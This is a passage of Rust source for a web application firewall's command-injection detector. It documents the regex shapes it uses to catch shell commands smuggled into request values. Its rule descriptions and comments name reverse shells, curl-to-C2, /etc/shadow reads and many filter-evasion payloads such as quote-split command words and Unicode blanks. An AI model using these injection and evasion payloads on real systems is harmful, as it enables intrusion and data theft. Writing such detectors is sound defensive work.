use std::ops::Range;
use std::sync::LazyLock;

use regex::{Regex, RegexSet};
use waf_common::{DetectionResult, Phase, RequestCtx};

use super::lane1_match::{self, DFA_2_MIB, Lane1Regex, SeparatorShape};
use super::{Check, Lane1BodyBudget, Lane1Detector};

pub(super) mod command_word;

use command_word::{Behind, CommandWord, Disguise, PrefixScan};

static RCE_DESCS: &[&str] = &[
    "shell command via pipe/semicolon (|; with command)",
    "$() command substitution",
    "backtick command substitution",
    "/etc/passwd path traversal",
    "/proc/self LFI",
    "/etc/shadow LFI",
    "&& chained command execution",
    "PHP code injection (<?php)",
    "cmd.exe execution",
    "PowerShell execution",
    "base64_decode() (common in webshells)",
    "system() call",
    "exec() call",
    "passthru() call",
    "shell_exec() call",
    "popen() call",
    "Windows %SYSTEMROOT%",
    "curl to external host (possible SSRF/C2)",
    "wget to external host",
    "nc/netcat reverse shell",
    "interpreter exec flag (sh -c / python -c / perl -e)",
];

// ── RCE-001 — separator followed by a shell command ──────────────────────────
//
// The original pattern was a bare `[|;`]\s*(cat|ls|…|id|…)` and blocked
// any text that merely *contained* a pipe next to a common word:
// `name | id | email` (an API field list), a markdown table row
// `| id | name | php |`, a cookie string `sid=abc; id=42`, or the
// inline code span `` `ls -la` `` in a doc. That is a 403 on ordinary
// business traffic, so the pattern now demands the *structure* of an
// injection instead of the presence of a word. Three discriminations,
// all of them things a regex can still see:
//
//  1. **Value-boundary prefix** — the separator must directly follow ONE
//     unbroken token that itself starts at a value boundary (start of
//     input, `=`, `"`, `:`, `,`, `[`, `{`, `(`, `?`, `'`). An injected
//     payload is appended to a parameter value (`?cmd=1;id`,
//     `{"cmd":"x|whoami"}`), so the data always sits directly in front
//     of the separator. Prose and tables put whitespace there
//     (`name | id`, `cd /tmp && rm -rf build`, `` Use `ls -la` ``) and
//     no longer match. This is the regex-level stand-in for the AST
//     rule's "leading stage must be a bare injected value"
//     (`rce_ast.cmd_chain_injection` in content_security/detectors.rs).
//  2. **Lower-case only** — only a lower-case name actually executes on
//     a POSIX backend, so dropping `(?i)` removes title-cased prose
//     (`Alexa | Echo Dot`, `Status | ID`) for free.
//  3. **Command class decides how much context is required**:
//       * unambiguous names (`whoami`, `mkfifo`, `wget`, …) are never
//         field names, so a bare occurrence is enough;
//       * ambiguous names (`id`, `cat`, `ls`, `php`, `base64`, `rm`,
//         `echo`, …) are ordinary words, so they need either a non-pipe
//         separator (`;`, `&&`, backtick, `||` — `x;id`) or an argument
//         (`x|base64 -d`, `1|echo pwned`). `?sort=name|id` and
//         `{"encoding":"hex|base64"}` stay clean;
//       * destructive/exfil names (`rm`, `chmod`, `dd`, `curl`, …) get
//         the one relaxation that lets blanks sit before the separator,
//         but only with a flag or path argument — this is what makes
//         `x && rm -rf /` visible to Lane1 while a pasted transcript
//         (`cd /tmp && rm -rf build`) still passes, because its separator
//         follows a *second* token, not the value head.
//
// A trailing `[^\w=.|-]`/end guard keeps `;id=42` (a cookie pair) and
// `|id|name|` (a field list) out while `;id` at the end of a value and
// `;id ` in front of an argument still fire.
//
// A shell skips any number of spaces and tabs after a separator and between a
// command and its argument, so those runs are unbounded here and in every
// shape below (`127.0.0.1;      id`). The space or tab between the value head
// and the separator stays refused in branches (a)-(c): that is what keeps
// `name | id` clean. A no-break space, vertical tab, CR or other blank that is
// not a space, tab or line feed is different: prose does not put one there,
// while the value-like head stops at it and a shell reads it as part of the
// word in front of the separator. Branch (d) admits it in its run in front of
// the separator; the bare forms are shape 7 below.
//
// Four further shapes are recognised, each scoped so the prose and field-list
// cases above stay clean. They are separate matchers (shapes 4 and 5 and branch
// (g) of shape 7 in [`SeparatorShape`], shape 6 in [`RCE_001_QUOTED`],
// branches (e) and (f) of shape 7 in [`RCE_001_PAD`]) reported as RCE-001, not
// alternatives of this one: added to [`RCE_SET`] they multiply the states its
// lazy DFA has to build, and on a 64 KiB body the set falls off the DFA and
// runs some 90 times slower. Shapes 4 and 5 and branch (g) are matched from
// their separators in linear time, as their own regexes fell off the lazy DFA
// on long runs of head chars. Each runs only on a value that holds the
// characters it needs.
//
//  4. **A lone `|` in front of an ambiguous name** (`127.0.0.1|id`). Branch (b)
//     refuses a single pipe because `?sort=name|id` is a field list, and that
//     stays true: the token in front of the pipe has to look like the value an
//     injection is appended to (it ends in a digit, as an address, port or id
//     does, or carries an inner `.` or `/`, as a host name or a path does), or
//     the pipe has to open the value. A word such as `name` qualifies for
//     neither, and a markdown row `| id |` is excluded by allowing no space
//     between an opening pipe and the command.
//  5. **A newline (CR or LF) as the separator**, for every command class. A
//     shell reads a line break as `;`, but multi-line prose puts one after
//     every line, so this branch takes the value-like head of (4), or a value
//     that opens with the line break, and asks more of what follows: an
//     unambiguous name must end the line or be followed by whitespace or a
//     separator, and an ambiguous one must stand alone on its line or carry a
//     flag, path or numeric argument. `Skills:\npython`, `Hello\ncat food`,
//     a YAML `id: 5` line and a pretty-printed JSON `"id": 1` key all stay
//     clean. A shell skips blank lines and trailing blanks, so any number of
//     blanks may precede the break and any number of further breaks or blanks
//     may follow it (`127.0.0.1 \n\nid`). Any blank other than a line break
//     counts in front of the break, a no-break space included: the value-like
//     head stops at it, and a shell does not run it as part of the command
//     word. A separator may also end the line (`127.0.0.1;\nid`,
//     `127.0.0.1 &&\n  id`), since the shell then reads the command on the
//     next line, and the run in front of that separator may hold a CR
//     (`127.0.0.1\r;\nid`); a CR with no separator behind it is the break
//     itself. The head stays value-like, so a multi-line `;` list
//     (`pets=dog;\ncat;\nfish`) stays clean.
//  6. **A command word wrapped whole in quotes right behind a separator**
//     (`127.0.0.1;'curl' http://…`). The shell strips the quotes, but the
//     same text is a quoted CSV field (`"a";"id"`) or a JSON string, so this
//     shape takes RCE-001's value-boundary prefix and a separator, and then
//     asks for an argument that looks like one: a flag, or a token holding a
//     `/`, `.`, `:` or digit. `whoami` and `uname` need no argument, but then
//     must end the value (or the JSON string holding it) or be followed by
//     another separator, so `x;'whoami' is a command` stays clean.
//  7. **A blank other than a space, tab or line feed in front of the
//     separator, with the command bare behind it**, in three branches:
//       * (e) behind any head, a run of Unicode blanks, VT or FF, then a
//         non-pipe separator with the command directly behind it
//         (`127.0.0.1\u{a0};id`), so French typography
//         (`Bonjour\u{a0}; cat est un chat`) stays clean;
//       * (f) behind any head, a run holding a CR, then any separator, with
//         blanks allowed after it (`127.0.0.1\r; id`). Prose and CSV put the
//         CR in front of an LF, which this run does not take;
//       * (g) behind the value-like head of shape 4, a run holding any blank
//         but a space, tab or line feed, then any separator, with blanks
//         allowed after it (`127.0.0.1\u{a0}; id`, `127.0.0.1\u{a0}|id`).
//         The run also takes an invisible non-blank, a control or a
//         zero-width char (`x=1\u{200b}|id`, B57): the head stops at it, and
//         a shell reads it as part of the word in front of the separator.
//  8. **A command behind a head of any length** (B57). The one-token head of
//     (1) is what an attacker controls, so a blank, an option or a quote put
//     in front of the separator (`8.8.8.8 -c 1;id`, `a b&&id`) took a command
//     out of branches (a)-(c). Here the head is free, and what follows the
//     command decides instead, in three branches (see [`MultiTokenHead`]):
//       * (h1) a `;`, `&` or backtick separator (one or two of them) or `||`,
//         right behind a char that is neither blank nor a separator, then a
//         command that ends the value (the end, or a `;`, `&`, backtick,
//         quote, backslash, line break or `<` behind it and the spaces and
//         tabs before it), or a command with a flag or path argument as in
//         (d), or a word quoted whole as in shape 6. The `;` that closes a
//         character reference (`&quot;`, `&#59;`) is no separator here.
//         `rm is a Unix command; echo prints text`,
//         `It is an example; id est, a case` and `The server is down; curl
//         returns 503` stay clean: an ordinary word follows the command;
//       * (h2) a lone `|` behind a head of two or more words that starts at
//         the value (the start, or a `"`, `'` or `=`), with the same tails.
//         A single word in front of the pipe stays shape 4's: `sort=name|id`
//         and `{"shells":"sh|bash|zsh"}` are field lists;
//       * (h3) a line break, with the blanks shape 5 allows around it, behind
//         such a head, then a command that ends the value or a quoted word.
//         Multi-line text stays clean because a line that starts after a
//         line break is not at a value boundary.
//     The space or tab in front of the separator stays refused in (h1) and
//     (h2), as in (a)-(c): padded CSV and prose (`name    ;    id`, `cd /tmp
//     && rm -rf build`) keep their verdicts.
//  9. **A command word split by shell quoting right behind any separator**
//     (B57): `;`, `&`, `|`, a backtick or a line break, the spaces and tabs
//     after it, then a word that the quote removal below turns into a command
//     name (`a b;n'c' evil 9001`, `x -c1;w'h'oami`). Splitting the command
//     word is itself the evasion, so neither the head nor an argument is
//     asked for, and the guard behind the name is looser than branch (a)'s:
//     only a word char or a `.` (`w'h'oamix`, `w'h'oami.txt`) keeps it
//     clean. A pipe, which (a) refuses for field lists (`|id|name|`), and an
//     `=` or `-` (`;i'd'$1|x`, `;i'd'$1=`) do not: a field list holds no
//     split command word.
// 10. **A disguised command word behind the prefixes of a command** (B109).
//     A shell reads a subshell `(`, a brace group `{ `, `! `, assignments
//     (`x=1 `), redirections (`>x `, `2>/dev/null `) and the prefix words
//     `time`, `exec`, `env`, `nohup`, `command` and `builtin` (with their
//     options) before the command word, so behind any separator of shape 9
//     those are read past first (see [`command_word`]), and the command word
//     is then read the way the shell removes its quotes, ANSI-C quotes
//     (`$'\x77'`) and backslash escapes included (`;\id`). A word that
//     quoting, an ANSI-C escape, a line continuation or an empty expansion
//     hid matches when it is a command name, exactly: `; i'd say` and
//     `;w'h'oami.txt` stay clean. A
//     word quoted whole (`;'id'`) is also a quoted CSV field or a JSON
//     string, so it takes (h1)'s separator run with no blank or quote in
//     front of it, and behind it the end of the value (or of the JSON string
//     holding it), a `&`, backtick or redirection, or, for shape 6's names,
//     shape 6's argument: `"name";"id"`, `name;"id";"cat"` and `x || 'sh'`
//     stay clean.
//     A word only backslashes in front of its letters changed (`;\id`) is
//     read like one quoted whole, with any command name taking the argument:
//     a regular expression (`(\d|\d\d)`), TeX and a JSON string's own
//     escapes (`{"l":"a;\nb;\nc"}`) write words that way too. A prefix word
//     alone is prose (`; time is money`); the disguised word behind it is
//     what matches.
// 11. **Shape 8's command behind the prefixes of a command** (B111). Shape 8
//     asks its tail right behind its separator, so the same prefixes put in
//     front of a command written plainly (`127.0.0.1;(curl http://…)`,
//     `x;time id`, `x;x=1 id -u`) took it out of shape 8. Wherever shape 8
//     asks its tail ((h1), (h2) and (h3), with their heads), the prefixes
//     are read past first, as in shape 10, and the same tail is asked behind
//     them. A subshell's `)` also ends a command of branches (a) and (b)
//     (`x;(id)`), when what shape 8 asks behind a command that ends the value
//     follows it. A prefix word or assignment in prose stays clean as shape
//     8's own prose does: an ordinary word, not a command, follows it
//     (`x; time is money`, `a; x=1 then time it`). Ordinary text writes a
//     plain command far more often than a disguised one, so where the
//     prefixes are read through text that is no shell command line, as in a
//     JSON body read undecoded or a list of strings in code, a command behind
//     them needs an argument (a flag, a path or a URL), in shapes 12 and 13
//     too: a header block in a JSON string
//     (`"text/plain; charset=utf-8\r\nContent-Transfer-Encoding: base64\r\n"`)
//     stays clean (see [`command_word`]).
// 12. **A command behind shapes 4 and 5's heads and the prefixes of a
//     command** (B111). Shapes 4 and 5 ask their command right behind a pipe
//     or line break that follows a single value-like word or opens the value,
//     so the same prefixes took it out of them (`127.0.0.1|(cat /etc/x)`,
//     `127.0.0.1\n(id -u)`). Behind those heads, the prefixes are read past
//     as in shape 11. Behind the pipe, shape 8's tail is asked as shape 11
//     asks it behind (h2)'s lone pipe, and so is what shape 4 and branch (a)
//     ask unprefixed (`127.0.0.1|x=1 cat .env`), behind a subshell with the
//     subshell's guard (`127.0.0.1|(id)>x`). A closure's parameter list in
//     code (`.map(|(id, v)| …)`, `|(id)|`) is no such command. Behind the
//     line break, shape 5's command is asked, or one a subshell's `)` ends
//     (`127.0.0.1\n(id)`). See [`SeparatorShape::prefixed_matches`].
// 13. **A command behind the heads of RCE-001's base pattern and shape 7 and
//     the prefixes of a command** (B111). Behind RCE-001's token head and
//     its separator runs, and behind the heads and blank runs of shape 7,
//     the same prefixes took a command out of branches (a) to (g)
//     (`127.0.0.1;(cat .env)`, `abc|time curl …`, `127.0.0.1 ;(rm -f x)`,
//     `127.0.0.1\u{a0}|(cat .env)`). Behind those heads and runs the
//     prefixes are read past as in shape 11, and the command is asked as the
//     branches that apply there ask it unprefixed: (a) and (b)'s command and
//     guard behind a glued run with no pipe or `||`, (a)'s or (c)'s behind a
//     glued lone pipe or a run that holds one, (d)'s behind any blank run,
//     and (e) to (g)'s behind theirs. So behind the prefixes RCE-001 asks
//     what it asks without them for the same head, blank run and separator
//     run, shape 8's tail alone being asked only where shape 8 alone applies.
//     Behind a subshell among the prefixes, every guarded command takes the
//     subshell's guard, which refuses what the parameter list of a closure or
//     lambda in code puts behind its first name (`a;(id) => id`,
//     `x||(id==0)`). See [`SeparatorShape::prefixed_token_matches`].
//
// Shapes 10 to 13 read the prefixes at any count and length, as a shell does
// (B114). What keeps them linear is how each walk over a value reads the
// separator bytes inside its runs of prefixes: a run that crosses more of
// them than an allowance, where an earlier run of the same walk read past
// that allowance, is cut, and each of these shapes counts what stands behind
// a cut run as a command it matches, behind the same heads and separators as
// a command it reads there (see [`command_word`]).
//
// [`RceCheck::check`] also runs all of them over a copy of each value with the
// shell's word-splitting quotes, empty expansions and line continuations
// removed (see [`without_shell_quoting`]), so `w'h'oami`, `c"u"rl`,
// `who$()ami` and `;$1 id` read as the commands a shell would run.
//
// The run after an opener in the value-boundary prefix holds no opener (the
// "last opener" form). The old run allowed them, but every opener is itself a
// run char, so a match whose run holds one is also a match that starts at the
// last such opener, with a shorter opener-free run and the same end; the
// narrowed form matches the same values and keeps the lazy DFA small. The same
// holds for RCE-003 and RCE-007, which share the prefix, and for the head of
// shape 7's branches (e) and (f); the value-like heads of shapes 4 and 5 and of
// shape 7's branch (g) are checked from the nearest opener the same way in
// [`SeparatorShape`].
const RCE_001: &str = concat!(
    // (1) value-boundary prefix
    r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})"#,
    r"(?:",
    // (a) any separator + unambiguous command, bare
    r"[|;&`]{1,2}[ \t]*",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (b) non-pipe separator + ambiguous command, bare
    r"(?:[;&`]{1,2}|\|\|)[ \t]*",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
    r"|",
    // (c) any separator + ambiguous command carrying an argument
    r"[|;&`]{1,2}[ \t]*",
    r"(?:cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"[ \t]+[^\s;|&"'\]}]"#,
    r"|",
    // (d) blanks other than a line feed tolerated before the separator, but
    //     only for a destructive/exfil command with a flag or path argument
    r"[^\S\n]*[|;&`]{1,2}[ \t]*",
    r"(?:rm|chmod|chown|mkfifo|dd|shred|nc|ncat|netcat|wget|curl|base64|bash|sh|zsh|python[23]?|perl|ruby|php|cat)",
    r"[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,1}(?:[-+]{1,2}[a-z0-9]|[^\s;|&]{0,40}/)",
    r")",
);

/// RCE-001 shape 6: a command word wrapped whole in quotes right behind a
/// separator, followed by an argument, or (`whoami`, `uname`) by the end of the
/// value or another separator. A `"` counts as the end of the value: it closes
/// the JSON string the value sits in (`{"host":"1;'whoami'"}`).
///
/// Any run of blanks other than a line feed may sit in front of the separator
/// (`127.0.0.1    ;'curl' …`), as RCE-018/019 allow for the unquoted twin; a
/// vertical tab, form feed, CR or no-break space counts as a blank there,
/// because the value-like head stops at it while a shell reads it as part of
/// the word in front of the separator. A double quote may carry the backslash
/// JSON escapes it with (`{"host":"1;\"curl\" …"}`), because Lane 1 reads a
/// JSON body undecoded; the `\` of a closing `\"` also ends an argument-less
/// `whoami` or `uname`.
const RCE_001_QUOTED: &str = concat!(
    r#"(?:^[^\s|;&`]{0,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})[^\S\n]*"#,
    r"(?:[;&`\r\n]{1,2}|\|\|?)[ \t]*",
    r#"(?:(?:'(?:whoami|uname)'|\\?"(?:whoami|uname)\\?")[ \t]*(?:$|[;|&`\r\n"\\])"#,
    r"|(?:'(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)'",
    r#"|\\?"(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)\\?")"#,
    r#"[ \t]+(?:[-+]{1,2}[a-z0-9]|[^\s;,'"|&]{0,40}[/.:0-9]))"#,
);

/// RCE-001 shape 7, branches (e) and (f): a blank other than a space, tab or
/// line feed in front of the separator, with the command bare behind it; see
/// the shape list above. Branch (g), behind a value-like head, is
/// [`SeparatorShape::padded_matches`]: as part of this regex its head took the
/// lazy DFA off on long runs of head chars at any cache capacity. Every branch
/// needs a CR, VT, FF or non-ASCII blank and a separator, which is what
/// [`Rce001::may_hold_a_padded_separator`] checks.
const RCE_001_PAD: &str = concat!(
    r#"(?:^[^\s|;&`]{1,64}|[=?:,"'\[{(][^\s|;&`=?:,"'\[{(]{0,64})"#,
    r"(?:",
    // (e) a run of Unicode blanks, VT or FF, then a non-pipe separator
    r"[^\S \t\r\n]+(?:[;&`]{1,2}|\|\|)",
    r"|",
    // (f) a run holding a CR, then any separator and blanks
    r"[^\S\n]*\r[^\S\n]*(?:[;&`]{1,2}|\|\|?)[ \t]*",
    r")",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r"(?:$|[^\w=.|-])",
);

/// What RCE-001 shape 8's branches (h1) and (h2) ask of the text behind the
/// separator and the spaces and tabs after it, anchored where that text
/// starts (see [`MultiTokenHead`]):
///
/// * any command of branches (a) and (b) that ends the value: the end, or a
///   `;`, `&`, backtick, quote, backslash (a JSON-escaped quote), line break
///   or `<` (an XML end tag) behind it and the spaces and tabs before it. A
///   `|` is not an end, so `|id|name|` stays a field list;
/// * a destructive, exfiltration or unambiguous command with branch (d)'s
///   flag or path argument;
/// * `ls`, `dir`, `fish`, `exec`, `system`, `id` or `echo` with a flag or an
///   absolute path as its first argument (`id -u`, `ls /`): a word that only
///   holds a `/` somewhere (`and/or`) is not enough for these prose words;
/// * shape 6's command word quoted whole.
const RCE_001_HEAD_TAIL: &str = concat!(
    r"\A(?:",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"[ \t]*(?:$|[;&`"'\\\r\n<])"#,
    r"|",
    r"(?:rm|chmod|chown|mkfifo|dd|shred|nc|ncat|netcat|wget|curl|base64|bash|sh|zsh|python[23]?|perl|ruby|php|cat",
    r"|whoami|uname|passthru|popen|nmap)",
    r"[ \t]+(?:[^\s;|&]{1,40}[ \t]+){0,1}(?:[-+]{1,2}[a-z0-9]|[^\s;|&]{0,40}/)",
    r"|",
    r"(?:ls|dir|fish|exec|system|id|echo)[ \t]+(?:[-+]{1,2}[a-z0-9]|/)",
    r"|",
    r#"(?:'(?:whoami|uname)'|\\?"(?:whoami|uname)\\?")[ \t]*(?:$|[;|&`\r\n"\\])"#,
    r"|(?:'(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)'",
    r#"|\\?"(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)\\?")"#,
    r#"[ \t]+(?:[-+]{1,2}[a-z0-9]|[^\s;,'"|&]{0,40}[/.:0-9])"#,
    r")",
);

/// What RCE-001 shape 8's branch (h3) asks of the text behind the line break
/// and the line blanks after it, anchored where that text starts: a command of
/// branches (a) and (b) that ends the value (only blanks and line breaks up to
/// the end, or a `;`, `&`, backtick, quote, backslash or `<` behind it and the
/// spaces and tabs before it), or shape 6's command word quoted whole. A
/// command with an argument on a line of its own is shape 5's: behind a head
/// of words it is a pasted transcript (`Steps: cd /srv/app\nls -la`).
const RCE_001_HEAD_LINE_TAIL: &str = concat!(
    r"\A(?:",
    r"(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"(?:[ \t\r\n\x0b\x0c]*$|[ \t]*[;&`"'\\<])"#,
    r"|",
    r#"(?:'(?:whoami|uname)'|\\?"(?:whoami|uname)\\?")[ \t]*(?:$|[;|&`\r\n"\\])"#,
    r"|(?:'(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)'",
    r#"|\\?"(?:whoami|uname|curl|wget|nc|ncat|netcat|nmap|bash|zsh|sh|python[23]?|perl|ruby|php|cat|rm|chmod|base64|mkfifo)\\?")"#,
    r#"[ \t]+(?:[-+]{1,2}[a-z0-9]|[^\s;,'"|&]{0,40}[/.:0-9])"#,
    r")",
);

/// RCE-001 shape 9: a command name, then the end or any char but a word char
/// or a `.`. Matched on the command word after its quote removal, followed by
/// the char that followed the word in the value (see
/// [`MultiTokenHead::split_matches`]).
const RCE_001_SPLIT_WORD: &str = concat!(
    r"\A(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64",
    r"|chown|dd|shred|netcat)",
    r"(?:$|[^\w.])",
);

/// RCE-001 shape 10's argument behind a command word quoted whole or escaped:
/// shape 6's (a flag, or a token holding a `/`, `.`, `:` or digit), anchored
/// where the word ends (see [`MultiTokenHead::quoted_word_tail_matches`]).
const RCE_001_QUOTED_ARGUMENT: &str = r#"\A[ \t]+(?:[-+]{1,2}[a-z0-9]|[^\s;,'"|&]{0,40}[/.:0-9])"#;

/// RCE-001 shape 11's tail behind a subshell among the prefixes, for shape
/// 8's branches (h1) and (h2) and for shape 12's pipe: a command of branches
/// (a) and (b) that the subshell's `)` ends, then what [`RCE_001_HEAD_TAIL`]
/// asks behind a command that ends the value: the end, or a `;`, `&`,
/// backtick, quote, backslash, line break or `<` behind the `)` (and any
/// further `)`, spaces and tabs). Or such a command with a brace expansion
/// glued to its name, then blanks and an argument (`(cat{,} /etc/x)`): a
/// shell runs the name with the expansion's words as its first arguments.
const RCE_001_SUBSHELL_TAIL: &str = concat!(
    r"\A(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"(?:[ \t]*\)[ \t)]*(?:$|[;&`"'\\\r\n<])|\{[^\s{}()]*,[^\s{}()]*\}[ \t]+[^\s)])"#,
);

/// The same for shape 8's branch (h3), with what [`RCE_001_HEAD_LINE_TAIL`]
/// asks behind a command that ends the value: only blanks and line breaks up
/// to the end, or a `;`, `&`, backtick, quote, backslash or `<`; or a brace
/// expansion glued to the name, then blanks and an argument.
const RCE_001_SUBSHELL_LINE_TAIL: &str = concat!(
    r"\A(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64)",
    r#"(?:[ \t]*\)[ \t)]*(?:[ \t\r\n\x0b\x0c]*$|[ \t]*[;&`"'\\<])|\{[^\s{}()]*,[^\s{}()]*\}[ \t]+[^\s)])"#,
);

/// RCE-001 shape 14's tail (B115), anchored where the command starts: a
/// command of RCE-001 and an argument that looks like a command's, not like
/// prose: a flag or a token holding a `/` (one word may stand in front of it,
/// as in branch (d)), a dot file or relative path, a home path, or a dotted
/// name (a file with an extension or a host name, a letter after its last
/// dot and an end behind it); or a network command and an IPv4 address. A
/// plain word, a number or a `$` expansion is no argument here: prose and
/// code write those behind a command-named word.
const RCE_001_ARGUMENT_TAIL: &str = concat!(
    r"\A(?:whoami|uname|passthru|popen|mkfifo|chmod|nmap|ncat|wget|curl|bash|zsh",
    r"|cat|ls|dir|sh|fish|nc|python[23]?|perl|ruby|php|exec|system|id|rm|echo|base64",
    r"|chown|dd|shred|netcat)[ \t]+(?:",
    r"(?:[^\s;|&`]{1,40}[ \t]+)?(?:[-+]{1,2}[A-Za-z0-9]|[^\s;|&`]{0,40}/)",
    r"|\.{1,2}[A-Za-z0-9_/]",
    r"|~(?:$|[\s/A-Za-z0-9_])",
    r"|[A-Za-z0-9_-]{1,63}(?:\.[A-Za-z0-9_-]{1,63}){0,8}\.[A-Za-z][A-Za-z0-9_-]{0,62}(?::[0-9]{1,5})?",
    r#"(?:$|[\s;|&`"'<>)\\]))"#,
    r"|\A(?:curl|wget|nc|ncat|netcat|nmap)[ \t]+(?:[^\s;|&`]{1,40}[ \t]+)?",
    r#"[0-9]{1,3}(?:\.[0-9]{1,3}){3}(?::[0-9]{1,5})?(?:$|[\s;|&`"'<>)\\])"#,
);

/// The names of RCE-001's branch (a), which nothing but a command is called.
const UNAMBIGUOUS_NAMES: [&str; 12] = [
    "whoami", "uname", "passthru", "popen", "mkfifo", "chmod", "nmap", "ncat", "wget", "curl", "bash", "zsh",
];

/// RCE-001 shapes 8 and 9 (B57), 10 (B109), 11 (B111) and 14 (B115): a
/// command behind a head of any length, a command word split by shell quoting
/// behind any separator, a disguised command word behind the prefixes of a
/// command (a brace term read to its first word among the disguises), shape
/// 8's command behind those prefixes, and a command with a command-like
/// argument behind a separator run with or without blanks in front of it
/// ([`Self::padded_separator_matches`]). Matched from the
/// separators, like [`SeparatorShape`]: each separator is found once, the head
/// in front of it is read back to the nearest delimiter, and an anchored regex
/// reads the text behind it. The regex the three branches of shape 8 replace
/// is the oracle of the Lane 1 exactness test (`tests/lane1_exact_parity.rs`):
///
/// ```text
/// (?:[^\s;&|`#A-Za-z0-9]|(?:^|[^&#A-Za-z0-9])[#A-Za-z0-9]+)(?:[;&`]{1,2}|\|\|)[ \t]*TAIL
/// |&[#A-Za-z0-9]+(?:[&`][;&`]?|\|\|)[ \t]*TAIL
/// |(?:^|["'=])HEAD\|[ \t]*TAIL
/// |(?:^|["'=])HEAD[^\S\r\n]*[\r\n][\r\n \t\x0b\x0c]*LINE_TAIL
/// ```
///
/// with `HEAD` = ``[^"'=;|&`\r\n]*[^\s"'=;|&`][^\S\r\n]+[^"'=;|&`\r\n]*[^\s"'=;|&`]``
/// and `TAIL`, `LINE_TAIL` the bodies of [`RCE_001_HEAD_TAIL`] and
/// [`RCE_001_HEAD_LINE_TAIL`].
///
/// **Linear time.** A head is read back from its separator over chars that
/// are not delimiters (`"`, `'`, `=`, `;`, `|`, `&`, backtick, CR, LF), so no
/// two heads overlap. The spaces and tabs behind a separator end at the next
/// separator, and a command word holds no separator, so each is read for at
/// most two separator lengths. The anchored regexes read a bounded number of
/// chars past the command, apart from a run of blanks behind it, which ends at
/// the next separator or the end. Shapes 10 and 11 read the prefixes in
/// linear time per walk, and what stands behind them is tested a bounded
/// number of times per offset where they end (see [`command_word`]), so a
/// command shape 11 reaches behind prefixes, and the blanks behind it, are
/// read a bounded number of times too.
struct MultiTokenHead {
    tail: Regex,
    line_tail: Regex,
    split: Regex,
    quoted_argument: Regex,
    subshell_tail: Regex,
    subshell_line_tail: Regex,
    with_argument: Regex,
    argument_tail: Regex,
}

/// The tail shape 8 asks behind a separator and, for shapes 11 and 12, the
/// tail behind a subshell among the prefixes there, and the command with an
/// argument shape 11 asks behind prefixes read through code.
#[derive(Clone, Copy)]
struct Tails<'a> {
    tail: &'a Regex,
    subshell: &'a Regex,
    with_argument: &'a Regex,
}

impl Tails<'_> {
    /// The tail matches at the start of `rest`, or, when a subshell `(` was
    /// among the prefixes in front of it, a command its `)` ends does.
    fn match_at_start(self, rest: &str, in_subshell: bool) -> bool {
        starts_like_a_tail(rest) && (self.tail.is_match(rest) || (in_subshell && self.subshell.is_match(rest)))
    }

    /// Shape 11's tail behind `prefixes`, at the start of `rest`: as
    /// [`Self::match_at_start`] asks it, and, behind prefixes read through
    /// text that is no shell command line, only for a command that carries an
    /// argument (see [`lane1_match::RCE_001_COMMAND_WITH_ARGUMENT_REGEX`]).
    fn match_behind(self, rest: &str, prefixes: &command_word::Prefixes) -> bool {
        self.match_at_start(rest, prefixes.in_subshell) && (!prefixes.through_code || self.with_argument.is_match(rest))
    }
}

impl MultiTokenHead {
    fn build() -> Option<Self> {
        Some(Self {
            tail: RCE_001_HEAD_TAIL_REGEX.build()?,
            line_tail: RCE_001_HEAD_LINE_TAIL_REGEX.build()?,
            split: RCE_001_SPLIT_WORD_REGEX.build()?,
            quoted_argument: RCE_001_QUOTED_ARGUMENT_REGEX.build()?,
            subshell_tail: RCE_001_SUBSHELL_TAIL_REGEX.build()?,
            subshell_line_tail: RCE_001_SUBSHELL_LINE_TAIL_REGEX.build()?,
            with_argument: lane1_match::RCE_001_COMMAND_WITH_ARGUMENT_REGEX.build()?,
            argument_tail: RCE_001_ARGUMENT_TAIL_REGEX.build()?,
        })
    }

    /// Branches (h1) and (h2)'s tails.
    const fn chain_tails(&self) -> Tails<'_> {
        Tails {
            tail: &self.tail,
            subshell: &self.subshell_tail,
            with_argument: &self.with_argument,
        }
    }

    /// Branch (h3)'s tails.
